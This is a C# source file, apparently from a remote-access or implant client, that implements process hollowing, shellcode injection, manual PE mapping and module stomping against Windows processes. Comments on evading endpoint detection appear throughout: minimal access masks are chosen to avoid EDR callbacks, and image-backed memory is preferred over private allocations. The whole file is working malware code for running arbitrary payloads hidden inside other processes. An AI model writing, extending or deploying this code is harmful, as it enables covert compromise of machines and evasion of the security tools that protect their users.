using System;
using System.Runtime.InteropServices;

using Client.Evasion;

namespace Client.Injections
{
    internal static unsafe class ProcessHollow
    {
        // ── structs ───────────────────────────────────────────────────────────

        [StructLayout(LayoutKind.Sequential)]
        private struct STARTUPINFO
        {
            public uint   cb;
            public IntPtr lpReserved, lpDesktop, lpTitle;
            public uint   dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars;
            public uint   dwFillAttribute, dwFlags;
            public ushort wShowWindow, cbReserved2;
            public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct PROCESS_INFORMATION
        {
            public IntPtr hProcess, hThread;
            public uint   dwProcessId, dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr ExitStatus, PebBaseAddress, AffinityMask,
                          BasePriority, UniqueProcessId, InheritedFromUniqueProcessId;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct OBJECT_ATTRIBUTES
        {
            public uint   Length;
            public IntPtr RootDirectory, ObjectName, Attributes, SecurityDescriptor, SecurityQualityOfService;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct CLIENT_ID
        {
            public IntPtr UniqueProcess, UniqueThread;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct MEMORY_BASIC_INFORMATION64
        {
            public ulong BaseAddress;
            public ulong AllocationBase;
            public uint  AllocationProtect;
            public uint  __alignment1;
            public ulong RegionSize;
            public uint  State;
            public uint  Protect;
            public uint  Type;
            public uint  __alignment2;
        }

        // ── delegates ─────────────────────────────────────────────────────────

        [UnmanagedFunctionPointer(CallingConvention.Winapi, CharSet = CharSet.Unicode)]
        private delegate bool DCreateProcess(
            string lpApp, string lpCmd, IntPtr lpProcAttr, IntPtr lpThreadAttr,
            bool bInheritHandles, uint dwFlags, IntPtr lpEnv, string lpDir,
            ref STARTUPINFO si, out PROCESS_INFORMATION pi);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DZwQueryInformationProcess(
            IntPtr hProcess, uint cls, ref PROCESS_BASIC_INFORMATION pbi,
            uint len, ref uint retLen);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate bool DReadProcessMemory(
            IntPtr hProcess, IntPtr lpBase, byte[] buf, int size, out IntPtr read);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate bool DWriteProcessMemory(
            IntPtr hProcess, IntPtr lpBase, byte[] buf, int size, out IntPtr written);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtProtectVirtualMemory(
            IntPtr hProcess, ref IntPtr baseAddr, ref IntPtr regionSize,
            uint newProt, out uint oldProt);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate IntPtr DVirtualAllocEx(
            IntPtr hProcess, IntPtr lpAddr, UIntPtr dwSize,
            uint flAllocType, uint flProtect);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DResumeThread(IntPtr hThread);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate bool DCloseHandle(IntPtr h);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtCreateThreadEx(
            out IntPtr hThread, uint access, IntPtr objAttr,
            IntPtr hProcess, IntPtr startAddr, IntPtr param,
            uint createFlags, UIntPtr zeroBits, UIntPtr stackSize,
            UIntPtr maxStackSize, IntPtr attrList);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DWaitForSingleObject(IntPtr h, uint ms);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate bool DGetExitCodeProcess(IntPtr h, out uint code);

        // NtGetContextThread / NtSetContextThread take PCONTEXT (pointer to 16-byte aligned buffer)
        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtGetContextThread(IntPtr hThread, IntPtr pContext);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtSetContextThread(IntPtr hThread, IntPtr pContext);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtOpenProcess(
            out IntPtr hProcess, uint access,
            ref OBJECT_ATTRIBUTES objAttr, ref CLIENT_ID cid);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtGetNextThread(
            IntPtr hProcess, IntPtr hThread, uint access,
            uint attributes, uint flags, out IntPtr hNextThread);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtCreateSection(
            out IntPtr hSection, uint access, IntPtr objAttr,
            ref long maxSize, uint pageProt, uint allocationAttr, IntPtr hFile);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtMapViewOfSection(
            IntPtr hSection, IntPtr hProcess, ref IntPtr baseAddr,
            UIntPtr zeroBits, UIntPtr commitSize, IntPtr sectionOffset,
            ref UIntPtr viewSize, uint inheritDisp, uint allocType, uint win32Prot);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtUnmapViewOfSection(IntPtr hProcess, IntPtr baseAddr);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtQueryVirtualMemory(
            IntPtr hProcess, IntPtr baseAddr, uint infoClass,
            ref MEMORY_BASIC_INFORMATION64 mbi, UIntPtr len, out UIntPtr retLen);

        // Raw-buffer variant for class 2 (MemoryMappedFilenameInformation)
        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate uint DNtQueryVirtualMemoryRaw(
            IntPtr hProcess, IntPtr baseAddr, uint infoClass,
            IntPtr buf, UIntPtr len, out UIntPtr retLen);

        // ── resolved delegates ────────────────────────────────────────────────

        private static DCreateProcess             _createProcess;
        private static DZwQueryInformationProcess _zwQueryInfo;
        private static DReadProcessMemory         _readMem;
        private static DWriteProcessMemory        _writeMem;
        private static DNtProtectVirtualMemory    _ntProtectVm;
        private static DVirtualAllocEx            _virtualAllocEx;
        private static DResumeThread              _resumeThread;
        private static DCloseHandle               _closeHandle;
        private static DNtCreateThreadEx          _ntCreateThreadEx;
        private static DWaitForSingleObject       _waitForSingleObject;
        private static DGetExitCodeProcess        _getExitCodeProcess;
        private static DNtGetContextThread        _ntGetContext;
        private static DNtSetContextThread        _ntSetContext;
        private static DNtOpenProcess             _ntOpenProcess;
        private static DNtGetNextThread           _ntGetNextThread;
        private static DNtCreateSection           _ntCreateSection;
        private static DNtMapViewOfSection        _ntMapViewOfSection;
        private static DNtUnmapViewOfSection      _ntUnmapViewOfSection;
        private static DNtQueryVirtualMemory      _ntQueryVm;
        private static DNtQueryVirtualMemoryRaw   _ntQueryVmRaw;
        private static bool _resolved;

        private static bool Resolve()
        {
            if (_resolved) return true;

            IntPtr k32   = NativeHelper.GetModule("kernel32.dll");
            IntPtr ntdll = NativeHelper.GetModule("ntdll.dll");
            if (k32 == IntPtr.Zero || ntdll == IntPtr.Zero) return false;

            IntPtr p;

            p = NativeHelper.GetProc(k32, "CreateProcessW");
            if (p == IntPtr.Zero) return false;
            _createProcess = Marshal.GetDelegateForFunctionPointer<DCreateProcess>(p);

            p = NativeHelper.GetProc(ntdll, "ZwQueryInformationProcess");
            if (p == IntPtr.Zero) return false;
            _zwQueryInfo = Marshal.GetDelegateForFunctionPointer<DZwQueryInformationProcess>(p);

            p = NativeHelper.GetProc(k32, "ReadProcessMemory");
            if (p == IntPtr.Zero) return false;
            _readMem = Marshal.GetDelegateForFunctionPointer<DReadProcessMemory>(p);

            p = NativeHelper.GetProc(k32, "WriteProcessMemory");
            if (p == IntPtr.Zero) return false;
            _writeMem = Marshal.GetDelegateForFunctionPointer<DWriteProcessMemory>(p);

            p = NativeHelper.GetProc(ntdll, "NtProtectVirtualMemory");
            if (p == IntPtr.Zero) return false;
            _ntProtectVm = Marshal.GetDelegateForFunctionPointer<DNtProtectVirtualMemory>(p);

            p = NativeHelper.GetProc(k32, "VirtualAllocEx");
            if (p == IntPtr.Zero) return false;
            _virtualAllocEx = Marshal.GetDelegateForFunctionPointer<DVirtualAllocEx>(p);

            p = NativeHelper.GetProc(k32, "ResumeThread");
            if (p == IntPtr.Zero) return false;
            _resumeThread = Marshal.GetDelegateForFunctionPointer<DResumeThread>(p);

            p = NativeHelper.GetProc(k32, "CloseHandle");
            if (p == IntPtr.Zero) return false;
            _closeHandle = Marshal.GetDelegateForFunctionPointer<DCloseHandle>(p);

            p = NativeHelper.GetProc(ntdll, "NtCreateThreadEx");
            if (p == IntPtr.Zero) return false;
            _ntCreateThreadEx = Marshal.GetDelegateForFunctionPointer<DNtCreateThreadEx>(p);

            p = NativeHelper.GetProc(k32, "WaitForSingleObject");
            if (p == IntPtr.Zero) return false;
            _waitForSingleObject = Marshal.GetDelegateForFunctionPointer<DWaitForSingleObject>(p);

            p = NativeHelper.GetProc(k32, "GetExitCodeProcess");
            if (p == IntPtr.Zero) return false;
            _getExitCodeProcess = Marshal.GetDelegateForFunctionPointer<DGetExitCodeProcess>(p);

            p = NativeHelper.GetProc(ntdll, "NtGetContextThread");
            if (p == IntPtr.Zero) return false;
            _ntGetContext = Marshal.GetDelegateForFunctionPointer<DNtGetContextThread>(p);

            p = NativeHelper.GetProc(ntdll, "NtSetContextThread");
            if (p == IntPtr.Zero) return false;
            _ntSetContext = Marshal.GetDelegateForFunctionPointer<DNtSetContextThread>(p);

            p = NativeHelper.GetProc(ntdll, "NtOpenProcess");
            if (p == IntPtr.Zero) return false;
            _ntOpenProcess = Marshal.GetDelegateForFunctionPointer<DNtOpenProcess>(p);

            p = NativeHelper.GetProc(ntdll, "NtGetNextThread");
            if (p == IntPtr.Zero) return false;
            _ntGetNextThread = Marshal.GetDelegateForFunctionPointer<DNtGetNextThread>(p);

            p = NativeHelper.GetProc(ntdll, "NtCreateSection");
            if (p == IntPtr.Zero) return false;
            _ntCreateSection = Marshal.GetDelegateForFunctionPointer<DNtCreateSection>(p);

            p = NativeHelper.GetProc(ntdll, "NtMapViewOfSection");
            if (p == IntPtr.Zero) return false;
            _ntMapViewOfSection = Marshal.GetDelegateForFunctionPointer<DNtMapViewOfSection>(p);

            p = NativeHelper.GetProc(ntdll, "NtUnmapViewOfSection");
            if (p == IntPtr.Zero) return false;
            _ntUnmapViewOfSection = Marshal.GetDelegateForFunctionPointer<DNtUnmapViewOfSection>(p);

            p = NativeHelper.GetProc(ntdll, "NtQueryVirtualMemory");
            if (p == IntPtr.Zero) return false;
            _ntQueryVm    = Marshal.GetDelegateForFunctionPointer<DNtQueryVirtualMemory>(p);
            _ntQueryVmRaw = Marshal.GetDelegateForFunctionPointer<DNtQueryVirtualMemoryRaw>(p);

            _resolved = true;
            return true;
        }

        // ── public entry point ────────────────────────────────────────────────

        // Auto-detect payload type by MZ header.
        // pid != 0  → inject into existing process (no spawn, no PEB patch, quieter)
        // pid == 0  → spawn target suspended and hollow it
        internal static bool Inject(byte[] payload, uint pid = 0, string spawnTarget = null)
        {
            if (payload == null || payload.Length < 2) return false;
            bool isPE = payload[0] == 0x4D && payload[1] == 0x5A;
            if (pid != 0)
                return isPE ? InjectPEIntoProcess(payload, pid) : InjectShellcodeIntoProcess(payload, pid);
            return isPE ? InjectPE(payload, spawnTarget) : InjectShellcode(payload, spawnTarget);
        }

        // ── shellcode injection ───────────────────────────────────────────────

        // Spawn host suspended, copy shellcode to fresh RX page,
        // patch EP with 14-byte JMP trampoline, resume.
        private static bool InjectShellcode(byte[] shellcode, string target = null)
        {
            if (shellcode == null || shellcode.Length == 0) return false;
            if (!Resolve()) return false;

            string cmd = target ?? BuildHost();
            if (!SpawnSuspended(cmd, out PROCESS_INFORMATION pi))
                return false;

            try
            {
                if (!GetHostEP(pi.hProcess, out IntPtr ep, out _))
                    return false;

                IntPtr cave = NtAllocVm(pi.hProcess, IntPtr.Zero, (uint)shellcode.Length, 0x04 /* RW */);
                if (cave == IntPtr.Zero) return false;

                if (!NtWriteVm(pi.hProcess, cave, shellcode, shellcode.Length))
                    return false;

                NtProtVm(pi.hProcess, cave, (IntPtr)shellcode.Length, 0x20 /* RX */, out _);

                if (!SetThreadRip(pi.hThread, cave))
                    WriteTrampoline(pi.hProcess, ep, cave);

                _resumeThread(pi.hThread);
                return true;
            }
            finally
            {
                _closeHandle(pi.hProcess);
                _closeHandle(pi.hThread);
            }
        }

        // ── PE injection (Manual Map into hollow host) ────────────────────────

        private static bool InjectPE(byte[] peBytes, string target = null)
        {
            if (peBytes == null || peBytes.Length < 0x200) return false;
            if (IntPtr.Size != 8) return false; // x64 injector required
            if (!Resolve()) return false;

            fixed (byte* raw = peBytes)
            {
                if (*(ushort*)raw != 0x5A4D) return false;

                uint   lfanew     = *(uint*)(raw + 0x3C);
                // nth needs at least 0x100 bytes for all data directory reads (last: 0xF8+4)
                if (lfanew + 0x100u > (uint)peBytes.Length) return false;
                byte*  nth        = raw + lfanew;
                if (*(uint*)nth != 0x00004550) return false;
                if (*(ushort*)(nth + 0x18) != 0x020B) return false; // PE32+ only

                ushort numSections   = *(ushort*)(nth + 6);
                ushort optHdrSz      = *(ushort*)(nth + 0x14);
                // secTable starts at nth+24+optHdrSz; each section entry is 40 bytes
                if (lfanew + 24u + optHdrSz + (uint)numSections * 40u > (uint)peBytes.Length) return false;
                uint   sizeOfImage   = *(uint*)(nth + 0x50);
                uint   sizeOfHeaders = *(uint*)(nth + 0x54);
                uint   epRva         = *(uint*)(nth + 0x28);
                ulong  prefBase      = *(ulong*)(nth + 0x30);
                uint   importRva     = *(uint*)(nth + 0x90);
                uint   relocRva      = *(uint*)(nth + 0xA8);
                uint   relocSize     = *(uint*)(nth + 0xAC);
                uint   tlsRva        = *(uint*)(nth + 0xC0); // data dir 9  = TLS
                uint   excRva        = *(uint*)(nth + 0xA0); // data dir 3  = exception (.pdata)
                uint   excSize       = *(uint*)(nth + 0xA4);
                uint   delayRva      = *(uint*)(nth + 0xF8); // data dir 13 = delay import
                uint   loadCfgRva    = *(uint*)(nth + 0xD0); // data dir 10 = load config

                byte* secTable = nth + 4 + 20 + optHdrSz;

                // Build section map for RVA→FileOffset conversion
                // Each entry: (vAddr, vSize, rawOff, rawSize, chars)
                int ns = numSections;
                uint[] svAddr  = new uint[ns], svSize = new uint[ns],
                       srawOff = new uint[ns], srawSz = new uint[ns],
                       schars  = new uint[ns];
                for (int i = 0; i < ns; i++)
                {
                    byte* s    = secTable + i * 40;
                    svSize [i] = *(uint*)(s + 8);
                    svAddr [i] = *(uint*)(s + 12);
                    srawSz [i] = *(uint*)(s + 16);
                    srawOff[i] = *(uint*)(s + 20);
                    schars [i] = *(uint*)(s + 36);
                }

                // RVA → raw file offset using section table.
                // Use max(VirtualSize, SizeOfRawData) as the section's RVA range upper bound —
                // some PEs have VirtualSize < SizeOfRawData for data dirs that fall in padding.
                uint RvaToOff(uint rva)
                {
                    for (int i = 0; i < ns; i++)
                    {
                        uint spanSize = Math.Max(svSize[i], srawSz[i]);
                        if (rva >= svAddr[i] && rva < svAddr[i] + spanSize)
                            return srawOff[i] + (rva - svAddr[i]);
                    }
                    return rva; // header range — RVA == file offset
                }

                if (!SpawnSuspended(target ?? BuildHost(), out PROCESS_INFORMATION pi))
                    return false;

                try
                {
                    if (!GetHostEP(pi.hProcess, out IntPtr hostEP, out IntPtr pebImageBaseField))
                        return false;

                    // Prefer module stomping (MEM_IMAGE) over VirtualAllocEx (MEM_PRIVATE).
                    // Pass prefBase so we pick the candidate with smallest reloc delta.
                    // Fall back to NtAllocateVirtualMemory when no suitable victim found.
                    bool stomped = false;
                    IntPtr imageBase = FindStompTarget(pi.hProcess, sizeOfImage, prefBase);
                    if (imageBase != IntPtr.Zero)
                    {
                        stomped = true;
                    }
                    else
                    {
                        imageBase = NtAllocVm(pi.hProcess, new IntPtr((long)prefBase), sizeOfImage, 0x04);
                        if (imageBase == IntPtr.Zero) return false;
                    }

                    long delta = imageBase.ToInt64() - (long)prefBase;
#if DEBUG
                    Console.WriteLine($"[DBG] InjectPE imageBase=0x{imageBase.ToInt64():X} delta=0x{delta:X} stomped={stomped} tls={tlsRva:X} exc={excRva:X}/{excSize:X}");
#endif

                    // Patch PEB.ImageBaseAddress so GetModuleHandle(NULL) returns our image
                    if (pebImageBaseField != IntPtr.Zero)
                    {
                        byte[] ibBytes = BitConverter.GetBytes(imageBase.ToInt64());
                        NtWriteVm(pi.hProcess, pebImageBaseField, ibBytes, ibBytes.Length);
                    }

                    // Copy headers
                    byte[] hdrs = new byte[sizeOfHeaders];
                    Buffer.BlockCopy(peBytes, 0, hdrs, 0, (int)sizeOfHeaders);
                    NtWriteVm(pi.hProcess, imageBase, hdrs, hdrs.Length);

                    // Copy sections
                    for (int i = 0; i < ns; i++)
                    {
                        if (srawSz[i] == 0) continue;
                        uint copyLen = Math.Min(srawSz[i], svSize[i] > 0 ? svSize[i] : srawSz[i]);
                        if (srawOff[i] + copyLen > (uint)peBytes.Length) return false;
                        byte[] sec = new byte[copyLen];
                        Buffer.BlockCopy(peBytes, (int)srawOff[i], sec, 0, (int)copyLen);
                        NtWriteVm(pi.hProcess, new IntPtr(imageBase.ToInt64() + svAddr[i]),
                            sec, sec.Length);
                    }

                    // Base relocations
                    if (delta != 0 && relocRva != 0 && relocSize != 0)
                    {
                        uint end = relocRva + relocSize;
                        uint cur = relocRva;
                        while (cur < end)
                        {
                            uint fileOff = RvaToOff(cur);
                            if (fileOff + 8 > (uint)peBytes.Length) break;
                            fixed (byte* rb = peBytes)
                            {
                                uint pageRva   = *(uint*)(rb + fileOff);
                                uint blockSize = *(uint*)(rb + fileOff + 4);
                                if (blockSize < 8) break;
                                uint entries = (blockSize - 8) / 2;
                                for (uint e = 0; e < entries; e++)
                                {
                                    uint entOff = fileOff + 8 + e * 2;
                                    if (entOff + 2 > (uint)peBytes.Length) break;
                                    ushort entry = *(ushort*)(rb + entOff);
                                    if ((entry >> 12) != 10) continue; // DIR64 only
                                    uint fieldRva    = pageRva + (uint)(entry & 0x0FFF);
                                    uint fieldFileOff = RvaToOff(fieldRva);
                                    if (fieldFileOff + 8 > (uint)peBytes.Length) continue;
                                    long orig    = BitConverter.ToInt64(peBytes, (int)fieldFileOff);
                                    byte[] patch = BitConverter.GetBytes(orig + delta);
                                    NtWriteVm(pi.hProcess,
                                        new IntPtr(imageBase.ToInt64() + fieldRva),
                                        patch, 8);
                                }
                                cur += blockSize;
                            }
                        }
                    }

                    ResolveIat(pi.hProcess, peBytes, imageBase, importRva, RvaToOff);
                    ResolveDelayIat(pi.hProcess, peBytes, imageBase, delayRva, RvaToOff);
                    SeedSecurityCookie(pi.hProcess, peBytes, imageBase, loadCfgRva, delta, RvaToOff);

                    // Apply section page protections
                    for (int i = 0; i < ns; i++)
                    {
                        if (svSize[i] == 0) continue;
                        uint prot = SectionCharsToProt(schars[i]);
                        NtProtVm(pi.hProcess, new IntPtr(imageBase.ToInt64() + svAddr[i]),
                            (IntPtr)svSize[i], prot, out _);
                    }
                    NtProtVm(pi.hProcess, imageBase, (IntPtr)sizeOfHeaders, 0x02 /* RO */, out _);

                    RunTlsCallbacks(pi.hProcess, peBytes, imageBase, tlsRva, delta, RvaToOff);

                    IntPtr realEp = new IntPtr(imageBase.ToInt64() + epRva);
                    IntPtr trampolineDest = BuildBootstrap(pi.hProcess, imageBase, excRva, excSize, realEp);

                    if (!SetThreadRip(pi.hThread, trampolineDest))
                        WriteTrampoline(pi.hProcess, hostEP, trampolineDest);

                    _resumeThread(pi.hThread);
                    return true;
                }
                finally
                {
                    _closeHandle(pi.hProcess);
                    _closeHandle(pi.hThread);
                }
            }
        }

        // ── inject into existing process ──────────────────────────────────────

        // Open an existing process by PID and inject shellcode into a new thread.
        // Does NOT touch existing threads — process continues running uninterrupted.
        private static bool InjectShellcodeIntoProcess(byte[] shellcode, uint pid)
        {
            if (!Resolve()) return false;
            if (!OpenExistingProcessHandle(pid, out IntPtr hProcess)) return false;
            try
            {
                IntPtr cave = NtAllocVm(hProcess, IntPtr.Zero, (uint)shellcode.Length, 0x04);
                if (cave == IntPtr.Zero) return false;

                if (!NtWriteVm(hProcess, cave, shellcode, shellcode.Length)) return false;

                NtProtVm(hProcess, cave, (IntPtr)shellcode.Length, 0x20 /* RX */, out _);

                // Spawn a new thread — process keeps running, no hijack
                RemoteCall(hProcess, cave, IntPtr.Zero);
                return true;
            }
            finally
            {
                _closeHandle(hProcess);
            }
        }

        private static bool InjectPEIntoProcess(byte[] peBytes, uint pid)
        {
            if (!Resolve()) return false;
            if (IntPtr.Size != 8) return false;
            if (!OpenExistingProcessHandle(pid, out IntPtr hProcess)) return false;
#if DEBUG
            Console.WriteLine($"[DBG] InjectPEIntoProcess hProcess=0x{hProcess.ToInt64():X} pid={pid}");
#endif
            try
            {
                fixed (byte* raw = peBytes)
                {
                    if (*(ushort*)raw != 0x5A4D) return false;
                    uint   lfanew     = *(uint*)(raw + 0x3C);
                    if (lfanew + 0x100u > (uint)peBytes.Length) return false;
                    byte*  nth        = raw + lfanew;
                    if (*(uint*)nth != 0x00004550) return false;
                    if (*(ushort*)(nth + 0x18) != 0x020B) return false;

                    ushort numSections   = *(ushort*)(nth + 6);
                    ushort optHdrSz      = *(ushort*)(nth + 0x14);
                    if (lfanew + 24u + optHdrSz + (uint)numSections * 40u > (uint)peBytes.Length) return false;
                    uint   sizeOfImage   = *(uint*)(nth + 0x50);
                    uint   sizeOfHeaders = *(uint*)(nth + 0x54);
                    uint   epRva         = *(uint*)(nth + 0x28);
                    ulong  prefBase      = *(ulong*)(nth + 0x30);
                    uint   importRva     = *(uint*)(nth + 0x90);
                    uint   relocRva      = *(uint*)(nth + 0xA8);
                    uint   relocSize     = *(uint*)(nth + 0xAC);
                    uint   tlsRva        = *(uint*)(nth + 0xC0);
                    uint   excRva        = *(uint*)(nth + 0xA0);
                    uint   excSize       = *(uint*)(nth + 0xA4);
                    uint   delayRva      = *(uint*)(nth + 0xF8);
                    uint   loadCfgRva    = *(uint*)(nth + 0xD0);

                    byte* secTable = nth + 4 + 20 + optHdrSz;
                    int ns = numSections;
                    uint[] svAddr  = new uint[ns], svSize = new uint[ns],
                           srawOff = new uint[ns], srawSz = new uint[ns],
                           schars  = new uint[ns];
                    for (int i = 0; i < ns; i++)
                    {
                        byte* s    = secTable + i * 40;
                        svSize [i] = *(uint*)(s + 8);
                        svAddr [i] = *(uint*)(s + 12);
                        srawSz [i] = *(uint*)(s + 16);
                        srawOff[i] = *(uint*)(s + 20);
                        schars [i] = *(uint*)(s + 36);
                    }

                    uint RvaToOff(uint rva)
                    {
                        for (int i = 0; i < ns; i++)
                        {
                            uint spanSize = Math.Max(svSize[i], srawSz[i]);
                            if (rva >= svAddr[i] && rva < svAddr[i] + spanSize)
                                return srawOff[i] + (rva - svAddr[i]);
                        }
                        return rva;
                    }

                    // For inject-into-existing: allocate near prefBase for zero/minimal delta.
                    // Stomping is skipped here — existing process DLLs rarely sit near prefBase,
                    // and a huge delta means full reloc sweep which is fragile for some PEs.
                    IntPtr imageBase = NtAllocVm(hProcess, new IntPtr((long)prefBase), sizeOfImage, 0x04);
                    if (imageBase == IntPtr.Zero) return false;

                    long delta = imageBase.ToInt64() - (long)prefBase;
#if DEBUG
                    Console.WriteLine($"[DBG] InjectPEIntoProcess imageBase=0x{imageBase.ToInt64():X} delta=0x{delta:X} soi=0x{sizeOfImage:X} ep=0x{epRva:X}");
#endif

                    // Headers
                    byte[] hdrs = new byte[sizeOfHeaders];
                    Buffer.BlockCopy(peBytes, 0, hdrs, 0, (int)sizeOfHeaders);
                    NtWriteVm(hProcess, imageBase, hdrs, hdrs.Length);
#if DEBUG
                    Console.WriteLine($"[DBG] headers written");
#endif

                    // Sections
                    for (int i = 0; i < ns; i++)
                    {
                        if (srawSz[i] == 0) continue;
                        uint copyLen = Math.Min(srawSz[i], svSize[i] > 0 ? svSize[i] : srawSz[i]);
                        if (srawOff[i] + copyLen > (uint)peBytes.Length) return false;
                        byte[] sec = new byte[copyLen];
                        Buffer.BlockCopy(peBytes, (int)srawOff[i], sec, 0, (int)copyLen);
                        NtWriteVm(hProcess, new IntPtr(imageBase.ToInt64() + svAddr[i]),
                            sec, sec.Length);
                    }
#if DEBUG
                    Console.WriteLine($"[DBG] sections written");
#endif

                    // Relocations
                    if (delta != 0 && relocRva != 0 && relocSize != 0)
                    {
                        uint end = relocRva + relocSize;
                        uint cur = relocRva;
                        while (cur < end)
                        {
                            uint fileOff = RvaToOff(cur);
                            if (fileOff + 8 > (uint)peBytes.Length) break;
                            fixed (byte* rb = peBytes)
                            {
                                uint pageRva   = *(uint*)(rb + fileOff);
                                uint blockSize = *(uint*)(rb + fileOff + 4);
                                if (blockSize < 8) break;
                                uint entries = (blockSize - 8) / 2;
                                for (uint e = 0; e < entries; e++)
                                {
                                    uint entOff = fileOff + 8 + e * 2;
                                    if (entOff + 2 > (uint)peBytes.Length) break;
                                    ushort entry = *(ushort*)(rb + entOff);
                                    if ((entry >> 12) != 10) continue;
                                    uint fieldRva     = pageRva + (uint)(entry & 0x0FFF);
                                    uint fieldFileOff = RvaToOff(fieldRva);
                                    if (fieldFileOff + 8 > (uint)peBytes.Length) continue;
                                    long orig = BitConverter.ToInt64(peBytes, (int)fieldFileOff);
                                    NtWriteVm(hProcess, new IntPtr(imageBase.ToInt64() + fieldRva),
                                        BitConverter.GetBytes(orig + delta), 8);
                                }
                                cur += blockSize;
                            }
                        }
                    }

                    // IAT
                    ResolveIat(hProcess, peBytes, imageBase, importRva, RvaToOff);
                    ResolveDelayIat(hProcess, peBytes, imageBase, delayRva, RvaToOff);
#if DEBUG
                    Console.WriteLine($"[DBG] IAT resolved");
#endif

                    // Security cookie
                    SeedSecurityCookie(hProcess, peBytes, imageBase, loadCfgRva, delta, RvaToOff);

                    // Page protections
                    for (int i = 0; i < ns; i++)
                    {
                        if (svSize[i] == 0) continue;
                        NtProtVm(hProcess, new IntPtr(imageBase.ToInt64() + svAddr[i]),
                            (IntPtr)svSize[i], SectionCharsToProt(schars[i]), out _);
                    }
                    NtProtVm(hProcess, imageBase, (IntPtr)sizeOfHeaders, 0x02, out _);

                    // TLS callbacks
                    RunTlsCallbacks(hProcess, peBytes, imageBase, tlsRva, delta, RvaToOff);
#if DEBUG
                    Console.WriteLine($"[DBG] TLS done, building bootstrap excRva=0x{excRva:X} excSize=0x{excSize:X}");
#endif

                    // Bootstrap (RtlAddFunctionTable + JMP EP) then launch new thread
                    IntPtr realEp = new IntPtr(imageBase.ToInt64() + epRva);
                    IntPtr dest   = BuildBootstrap(hProcess, imageBase, excRva, excSize, realEp);
#if DEBUG
                    Console.WriteLine($"[DBG] bootstrap=0x{dest.ToInt64():X} realEp=0x{realEp.ToInt64():X}, calling RemoteCall");
#endif

                    // New thread — process keeps running, no hijack of existing threads
                    RemoteCall(hProcess, dest, IntPtr.Zero);
#if DEBUG
                    Console.WriteLine($"[DBG] RemoteCall done");
#endif
                    return true;
                }
            }
            finally
            {
                _closeHandle(hProcess);
            }
        }

        // Minimum access rights — ObRegisterCallbacks in EDR sees the requested mask;
        // PROCESS_ALL_ACCESS (0x1FFFFF) is a strong signal. We request only what we use:
        //   PROCESS_CREATE_THREAD | PROCESS_VM_WRITE | PROCESS_VM_READ |
        //   PROCESS_VM_OPERATION  | PROCESS_QUERY_INFORMATION
        private const uint PROC_ACCESS   = 0x043A; // CREATE_THREAD|VM_WRITE|VM_READ|VM_OPERATION|QUERY_INFO
        private const uint THREAD_ACCESS = 0x001A; // GET_CONTEXT|SET_CONTEXT|SUSPEND_RESUME

        // Open process handle only — used by inject-into-existing paths that create new threads.
        private static bool OpenExistingProcessHandle(uint pid, out IntPtr hProcess)
        {
            hProcess = IntPtr.Zero;
            var oa  = new OBJECT_ATTRIBUTES { Length = (uint)Marshal.SizeOf<OBJECT_ATTRIBUTES>() };
            var cid = new CLIENT_ID { UniqueProcess = new IntPtr((int)pid) };
            return _ntOpenProcess(out hProcess, PROC_ACCESS, ref oa, ref cid) == 0;
        }

        // Open process + first thread — used only by spawn/hollow path for thread hijack.
        private static bool OpenExistingProcess(uint pid, out IntPtr hProcess, out IntPtr hThread)
        {
            hProcess = IntPtr.Zero;
            hThread  = IntPtr.Zero;

            var oa  = new OBJECT_ATTRIBUTES { Length = (uint)Marshal.SizeOf<OBJECT_ATTRIBUTES>() };
            var cid = new CLIENT_ID { UniqueProcess = new IntPtr((int)pid) };
            if (_ntOpenProcess(out hProcess, PROC_ACCESS, ref oa, ref cid) != 0) return false;

            if (_ntGetNextThread(hProcess, IntPtr.Zero, THREAD_ACCESS, 0, 0, out hThread) != 0)
            {
                _closeHandle(hProcess);
                hProcess = IntPtr.Zero;
                return false;
            }
            return true;
        }

        // ── PE map helpers (shared between spawn and existing-process paths) ───

        private static void ResolveIat(IntPtr hProcess, byte[] peBytes, IntPtr imageBase,
            uint importRva, Func<uint, uint> rvaToOff)
        {
            if (importRva == 0) return;
            uint idtOff = rvaToOff(importRva);
            fixed (byte* rb = peBytes)
            {
                while (idtOff + 20 <= (uint)peBytes.Length)
                {
                    uint iltRva  = *(uint*)(rb + idtOff);
                    uint nameRva = *(uint*)(rb + idtOff + 12);
                    uint iatRva  = *(uint*)(rb + idtOff + 16);
                    if (nameRva == 0) break;

                    string dllName = ReadAsciiAtFileOff(peBytes, rvaToOff(nameRva));
                    if (dllName != null)
                    {
                        IntPtr hDll = LocalLoadLibrary(dllName);
                        if (hDll != IntPtr.Zero)
                            ResolveThunkArray(hProcess, peBytes, imageBase, hDll,
                                rvaToOff(iltRva != 0 ? iltRva : iatRva), iatRva, rvaToOff);
                    }
                    idtOff += 20;
                }
            }
        }

